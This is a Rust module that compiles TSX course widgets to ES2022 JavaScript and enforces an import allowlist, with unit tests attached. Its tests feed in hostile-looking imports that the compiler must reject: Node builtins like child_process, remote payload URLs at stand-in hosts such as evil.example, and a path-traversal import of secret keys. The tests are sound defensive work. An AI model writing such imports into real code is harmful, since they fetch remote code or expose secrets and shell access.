use std::path::Path;

use oxc_allocator::Allocator;
use oxc_ast::ast::{
    ExportAllDeclaration, ExportFromDeclaration, Expression, ImportDeclaration, ImportExpression,
};
use oxc_ast_visit::{walk, Visit};
use oxc_codegen::Codegen;
use oxc_diagnostics::OxcDiagnostic;
use oxc_parser::Parser;
use oxc_semantic::SemanticBuilder;
use oxc_span::{SourceType, Span};
use oxc_transformer::{ESTarget, JsxOptions, TransformOptions, Transformer, TypeScriptOptions};

/// Strict ESM import specifier allowlist for compiled course widgets.
pub const ALLOWED_WIDGET_IMPORTS: &[&str] = &[
    "react",
    "react/jsx-runtime",
    "@atelier/ui-primitives",
];

pub fn is_allowed_widget_import(specifier: &str) -> bool {
    ALLOWED_WIDGET_IMPORTS.contains(&specifier)
}

fn byte_offset_to_line_col(source: &str, byte_offset: usize) -> (usize, usize) {
    let clamped = byte_offset.min(source.len());
    // Ensure we slice on a valid UTF-8 char boundary.
    let mut safe_idx = clamped;
    while safe_idx > 0 && !source.is_char_boundary(safe_idx) {
        safe_idx -= 1;
    }

    let prefix = &source[..safe_idx];
    let mut line = 1usize;
    let mut last_newline_idx = 0usize;
    for (idx, ch) in prefix.char_indices() {
        if ch == '\n' {
            line += 1;
            last_newline_idx = idx + 1;
        }
    }
    let col = prefix[last_newline_idx..].chars().count() + 1;
    (line, col)
}

fn format_span_diagnostic(source: &str, filename: &str, span: Span, message: &str) -> String {
    let (line, col) = byte_offset_to_line_col(source, span.start as usize);
    format!("{filename}:{line}:{col}: {message}")
}

fn format_oxc_diagnostic(source: &str, filename: &str, diag: &OxcDiagnostic) -> String {
    let offset = diag
        .labels
        .first()
        .map(|label| label.offset() as usize)
        .unwrap_or(0);
    let (line, col) = byte_offset_to_line_col(source, offset);
    format!("{filename}:{line}:{col}: {}", diag.message)
}

struct ImportAllowlistChecker<'s> {
    source: &'s str,
    filename: &'s str,
    errors: Vec<String>,
}

impl<'s> ImportAllowlistChecker<'s> {
    fn new(source: &'s str, filename: &'s str) -> Self {
        Self {
            source,
            filename,
            errors: Vec::new(),
        }
    }

    fn check_specifier(&mut self, specifier: Option<&str>, span: Span, kind: &str) {
        let allowed = ALLOWED_WIDGET_IMPORTS.join(", ");
        match specifier {
            Some(spec) if is_allowed_widget_import(spec) => {}
            Some(spec) => {
                let msg = format!(
                    "Unauthorized {kind} \"{spec}\" (allowed imports: {allowed})"
                );
                self.errors
                    .push(format_span_diagnostic(self.source, self.filename, span, &msg));
            }
            None => {
                let msg = format!(
                    "Unauthorized non-UTF-8 {kind} specifier (allowed imports: {allowed})"
                );
                self.errors
                    .push(format_span_diagnostic(self.source, self.filename, span, &msg));
            }
        }
    }
}

impl<'a> Visit<'a> for ImportAllowlistChecker<'_> {
    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        self.check_specifier(it.source.value.as_str(), it.source.span, "import");
        walk::walk_import_declaration(self, it);
    }

    fn visit_export_from_declaration(&mut self, it: &ExportFromDeclaration<'a>) {
        self.check_specifier(it.source.value.as_str(), it.source.span, "re-export");
        walk::walk_export_from_declaration(self, it);
    }

    fn visit_export_all_declaration(&mut self, it: &ExportAllDeclaration<'a>) {
        self.check_specifier(it.source.value.as_str(), it.source.span, "re-export");
        walk::walk_export_all_declaration(self, it);
    }

    fn visit_import_expression(&mut self, it: &ImportExpression<'a>) {
        match &it.source {
            Expression::StringLiteral(lit) => {
                self.check_specifier(lit.value.as_str(), lit.span, "dynamic import");
            }
            _ => {
                let allowed = ALLOWED_WIDGET_IMPORTS.join(", ");
                let msg = format!(
                    "Dynamic import with non-literal specifier is not allowed (allowed imports: {allowed})"
                );
                self.errors.push(format_span_diagnostic(
                    self.source,
                    self.filename,
                    it.span,
                    &msg,
                ));
            }
        }
        walk::walk_import_expression(self, it);
    }
}

/// Parses, allowlist-validates, transforms (TypeScript + React Automatic JSX),
/// and emits ES2022 ESM JavaScript from a TSX course widget source string.
pub fn compile_tsx_widget(source_tsx: &str, filename: &str) -> Result<String, Vec<String>> {
    let allocator = Allocator::default();
    let source_type = SourceType::tsx();

    let parser_ret = Parser::new(&allocator, source_tsx, source_type).parse();
    if parser_ret.fatal_error || !parser_ret.diagnostics.is_empty() {
        let diagnostics: Vec<String> = parser_ret
            .diagnostics
            .iter()
            .map(|d| format_oxc_diagnostic(source_tsx, filename, d))
            .collect();
        if diagnostics.is_empty() {
            return Err(vec![format!("{filename}:1:1: Fatal TSX parse error")]);
        }
        return Err(diagnostics);
    }

    let mut program = parser_ret.program;

    // Enforce strict import allowlist across static imports, re-exports, and dynamic import().
    let mut checker = ImportAllowlistChecker::new(source_tsx, filename);
    checker.visit_program(&program);
    if !checker.errors.is_empty() {
        return Err(checker.errors);
    }

    let semantic_ret = SemanticBuilder::new()
        .with_check_syntax_error(true)
        .build(&program);
    if !semantic_ret.diagnostics.is_empty() {
        let diagnostics = semantic_ret
            .diagnostics
            .iter()
            .map(|d| format_oxc_diagnostic(source_tsx, filename, d))
            .collect();
        return Err(diagnostics);
    }

    let mut transform_options = TransformOptions::from(ESTarget::ES2022);
    transform_options.typescript = TypeScriptOptions::default();
    transform_options.jsx = JsxOptions::enable();

    let scoping = semantic_ret.semantic.into_scoping();
    let transform_ret = Transformer::new(&allocator, Path::new(filename), &transform_options)
        .build_with_scoping(scoping, &mut program);
    if !transform_ret.diagnostics.is_empty() {
        let diagnostics = transform_ret
            .diagnostics
            .iter()
            .map(|d| format_oxc_diagnostic(source_tsx, filename, d))
            .collect();
        return Err(diagnostics);
    }

    let codegen_ret = Codegen::new().build(&program);
    Ok(codegen_ret.code)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;

    #[test]
    fn compiles_valid_tsx_widget_composing_atelier_primitives() {
        let source = r#"
import React, { useState, useMemo } from "react";
import {
  SimulationFrame,
  ScrubbableNumber,
  ParameterBar,
  ProvenancePopover,
  type ParameterItem,
} from "@atelier/ui-primitives";

export interface QueueSimProps {
  params: Record<string, number>;
  setParam: (name: string, value: number) => void;
  resetParams: () => void;
  caption: string;
}

export function QueueSim({ params, setParam, resetParams, caption }: QueueSimProps) {
  const [ticks, setTicks] = useState<number>(10);
  const rate = params.rate ?? 4;

  const items: ParameterItem[] = useMemo(
    () => [
      {
        id: "rate",
        label: "Arrival rate",
        value: rate,
        min: 1,
        max: 20,
        step: 1,
        onChange: (next) => setParam("rate", next),
      },
    ],
    [rate, setParam],
  );

  return (
    <SimulationFrame
      title="Queue Depth"
      caption={caption}
      onReset={resetParams}
      controls={<ParameterBar parameters={items} />}
    >
      <ScrubbableNumber label="Ticks" value={ticks} min={1} max={100} onChange={setTicks} />
      <ProvenancePopover
        citation={{
          id: "c1",
          sourceType: "web",
          title: "Little's Law",
          excerpt: "L = lambda * W",
          retrievedAt: "2026-12-18T00:00:00Z",
          freshness: "verified-fresh",
        }}
      />
    </SimulationFrame>
  );
}
"#;

        let compiled = compile_tsx_widget(source, "QueueSim.tsx")
            .expect("valid TSX widget should compile cleanly");

        // TypeScript declarations and annotations must be stripped
        assert!(!compiled.contains("interface QueueSimProps"));
        assert!(!compiled.contains("type ParameterItem"));
        assert!(!compiled.contains("useState<number>"));

        // JSX must be lowered to React automatic jsx-runtime calls
        assert!(compiled.contains("react/jsx-runtime"));
        assert!(compiled.contains("export function QueueSim"));
        assert!(compiled.contains("@atelier/ui-primitives"));
        assert!(!compiled.contains("<SimulationFrame"));
    }

    #[test]
    fn compiles_existing_repository_seed_widgets() {
        let workspace_root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .parent()
            .expect("src-tauri has workspace parent")
            .to_path_buf();

        let seed_widgets = [
            "courses/distributed-rate-limiting/widgets/TokenBucketVsSlidingLogSim.tsx",
            "courses/bayesian-ab-testing/widgets/BetaPosteriorExplorer.tsx",
        ];

        for rel_path in seed_widgets {
            let full_path = workspace_root.join(rel_path);
            let source = fs::read_to_string(&full_path)
                .unwrap_or_else(|e| panic!("failed to read {rel_path}: {e}"));
            let filename = full_path
                .file_name()
                .and_then(|s| s.to_str())
                .unwrap_or("Widget.tsx");
            let compiled = compile_tsx_widget(&source, filename)
                .unwrap_or_else(|errs| panic!("failed to compile {rel_path}: {errs:?}"));
            assert!(compiled.contains("react/jsx-runtime"));
            assert!(compiled.contains("@atelier/ui-primitives"));
            assert!(!compiled.contains("<SimulationFrame"));
        }
    }

    #[test]
    fn returns_structured_line_column_diagnostics_for_syntax_errors() {
        let broken = r#"import { SimulationFrame } from "@atelier/ui-primitives";

export function BrokenWidget() {
  const x = (1 + ;
  return <SimulationFrame title="Broken"><div>{x}</div></SimulationFrame>;
}
"#;

        let errors = compile_tsx_widget(broken, "BrokenWidget.tsx")
            .expect_err("syntax error must fail compilation");
        assert!(!errors.is_empty());
        assert!(
            errors[0].starts_with("BrokenWidget.tsx:4:"),
            "expected structured filename:line:col diagnostic on line 4, got: {:?}",
            errors
        );
    }

    #[test]
    fn blocks_node_builtins_remote_urls_and_path_traversal_imports() {
        let cases = [
            (
                "NodeBuiltinFs.tsx",
                r#"import fs from "fs"; export const X = () => fs;"#,
                "\"fs\"",
            ),
            (
                "NodeBuiltinChildProcess.tsx",
                r#"import { exec } from "child_process"; export const X = () => exec;"#,
                "\"child_process\"",
            ),
            (
                "RemoteUrl.tsx",
                r#"import evil from "https://evil.example/payload.js"; export const X = () => evil;"#,
                "\"https://evil.example/payload.js\"",
            ),
            (
                "PathTraversal.tsx",
                r#"import secret from "../../secret/keys"; export const X = () => secret;"#,
                "\"../../secret/keys\"",
            ),
            (
                "UnauthorizedReExport.tsx",
                r#"export { readFileSync } from "node:fs";"#,
                "\"node:fs\"",
            ),
            (
                "UnauthorizedExportAll.tsx",
                r#"export * from "https://cdn.example/evil.js";"#,
                "\"https://cdn.example/evil.js\"",
            ),
            (
                "DynamicBuiltinImport.tsx",
                r#"export async function load() { return await import("child_process"); }"#,
                "\"child_process\"",
            ),
            (
                "DynamicVariableImport.tsx",
                r#"export async function load(url: string) { return await import(url); }"#,
                "non-literal specifier",
            ),
        ];

        for (filename, source, expected_fragment) in cases {
            let errors = compile_tsx_widget(source, filename)
                .expect_err(&format!("expected {filename} to be rejected"));
            assert!(
                errors.iter().any(|e| e.starts_with(&format!("{filename}:1:"))
                    && e.contains(expected_fragment)),
                "expected diagnostic for {filename} containing {expected_fragment}, got: {errors:?}"
            );
        }
    }

    #[test]
    fn permits_allowlisted_dynamic_imports() {
        let source = r#"
export async function loadPrimitives() {
  return await import("@atelier/ui-primitives");
}
"#;
        let compiled = compile_tsx_widget(source, "AllowedDynamic.tsx")
            .expect("allowlisted dynamic import should compile");
        assert!(compiled.contains("import(\"@atelier/ui-primitives\")"));
    }
}
